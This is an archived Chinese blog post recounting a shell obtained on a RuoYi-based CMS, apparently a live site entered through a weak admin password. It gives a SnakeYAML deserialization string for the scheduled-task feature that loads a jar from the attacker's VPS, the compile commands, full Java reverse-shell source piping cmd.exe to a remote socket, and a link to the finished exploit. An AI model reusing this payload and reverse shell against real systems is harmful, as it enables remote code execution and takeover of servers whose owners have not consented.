---
title: 记一次若依cms后台getshell
author: ctf
blog_name: 书鱼
blog_url: https://ctf.org.cn/
source_url: https://ctf.org.cn/2021/06/26/%E4%B9%8B%E5%89%8D%E7%9A%84/%E8%AE%B0%E4%B8%80%E6%AC%A1%E8%8B%A5%E4%BE%9Dcms%E5%90%8E%E5%8F%B0getshell
published_at: '2021-06-26'
archived_at: '2027-01-01'
category: 05-code-audit
tags: []
summary: 大晚上看了一个站，弱口令进了后台，是若依的二开。网上找了一下官方给的历史漏洞<https://doc.ruoyi.vip/ruoyi/document/kslj.html#%E5%8E%86%E5%8F%B2%E6%BC%8F%E6%B4%9E>，很不错全部修了，准备洗洗睡了。
  系统在后台浏览了一下功能，发现存在一个任...
license: 版权归原作者所有
content_hash: sha256:9acf82e82f08f1b9ebf3bf7f82b4e4de5ae226c60ef48feb9d33b6ebef8b141c
---

> **原文标题**：记一次若依cms后台getshell
> **作者 / 博客**：ctf（[书鱼](https://ctf.org.cn/)）
> **原文链接**：<https://ctf.org.cn/2021/06/26/%E4%B9%8B%E5%89%8D%E7%9A%84/%E8%AE%B0%E4%B8%80%E6%AC%A1%E8%8B%A5%E4%BE%9Dcms%E5%90%8E%E5%8F%B0getshell>
> **发布日期**：2021-06-26 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

大晚上看了一个站，弱口令进了后台，是若依的二开。网上找了一下官方给的历史漏洞<https://doc.ruoyi.vip/ruoyi/document/kslj.html#%E5%8E%86%E5%8F%B2%E6%BC%8F%E6%B4%9E>，很不错全部修了，准备洗洗睡了。

### 转机

系统在后台浏览了一下功能，发现存在一个任务调度的功能

![](./images/01.webp)

看了一下具体规则是可以动态调用任意类任意方法，而且若依里面有snakeyaml

![](./images/02.webp)

于是考虑用用artsploit攻击spring-cloud
<https://github.com/artsploit/yaml-payload>
改了一下代码

![](./images/03.webp)

编译

```
javac src/artsploit/AwesomeScriptEngineFactory.java
jar -cvf yaml-payload.jar -C src/ .
```

在vps上起一个http，把生成的yaml-payload.jar丢上面，新增一个定时任务。

![](./images/04.webp)

其中目标字符串改成

```
org.yaml.snakeyaml.Yaml.load('!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["vps/yaml-payload.jar"]]]]')
```

立即执行
好家伙

![](./images/05.webp)

### windows怎么反弹shell

目标站点是windows的，直接命令执行暴力反弹/上cs感觉不优雅，命令执行也没得回显
但是既然开始调用jar了，何不直接撸一个原生的shell反弹，类似于之前这篇文章[改写ysoserial解决常规shell失效问题](https://bkfish.gitee.io/2020/06/17/JAVA4-%E6%94%B9%E5%86%99ysoserial%E8%A7%A3%E5%86%B3%E5%B8%B8%E8%A7%84shell%E5%A4%B1%E6%95%88%E9%97%AE%E9%A2%98/)
直接写了一个windows的原生shell

```java
public class demo {
    public static void main(String[] args) throws java.io.IOException, InterruptedException {
        String host="ip";
        int port=port;
        String cmd="cmd.exe";
        Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
        java.net.Socket s=new java.net.Socket(host,port);
        java.io.InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
        java.io.OutputStream po=p.getOutputStream(),so=s.getOutputStream();
        while(!s.isClosed()) {
            while(pi.available()>0) {
                so.write(pi.read());
            }
            while(pe.available()>0) {
                so.write(pe.read());
            }
            while(si.available()>0) {
                po.write(si.read());
            }
            so.flush();
            po.flush();
            Thread.sleep(50);
            try {
                p.exitValue();
                break;
            }
            catch (Exception e){
            }
        };
        p.destroy();
        s.close();
    }
}
```

```
javac demo.java
javac
```

好家伙，还挺好用

![](./images/06.webp)

然后改写
AwesomeScriptEngineFactory

```java
package artsploit;

import javax.script.ScriptEngine;
import javax.script.ScriptEngineFactory;
import java.io.IOException;
import java.util.List;

public class AwesomeScriptEngineFactory implements ScriptEngineFactory {

    public AwesomeScriptEngineFactory() throws java.io.IOException, InterruptedException {
        try {

        String host="ip";
        int port=port;
        String cmd="cmd.exe";
        Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
        java.net.Socket s=new java.net.Socket(host,port);
        java.io.InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
        java.io.OutputStream po=p.getOutputStream(),so=s.getOutputStream();
        while(!s.isClosed()) {
            while(pi.available()>0) {
                so.write(pi.read());
            }
            while(pe.available()>0) {
                so.write(pe.read());
            }
            while(si.available()>0) {
                po.write(si.read());
            }
            so.flush();
            po.flush();
            Thread.sleep(50);
            try {
                p.exitValue();
                break;
            }
            catch (Exception e){
            }
        };
        p.destroy();
        s.close();
        } catch (IOException e) {
            e.printStackTrace();
        }
    }

    @Override
    public String getEngineName() {
        return null;
    }

    @Override
    public String getEngineVersion() {
        return null;
    }

    @Override
    public List<String> getExtensions() {
        return null;
    }

    @Override
    public List<String> getMimeTypes() {
        return null;
    }

    @Override
    public List<String> getNames() {
        return null;
    }

    @Override
    public String getLanguageName() {
        return null;
    }

    @Override
    public String getLanguageVersion() {
        return null;
    }

    @Override
    public Object getParameter(String key) {
        return null;
    }

    @Override
    public String getMethodCallSyntax(String obj, String m, String... args) {
        return null;
    }

    @Override
    public String getOutputStatement(String toDisplay) {
        return null;
    }

    @Override
    public String getProgram(String... statements) {
        return null;
    }

    @Override
    public ScriptEngine getScriptEngine() {
        return null;
    }
}
```

编译->丢vps->新建任务->反弹getshell

![](./images/07.webp)

完成exp<https://github.com/bkfish/yaml-payload-for-Win>
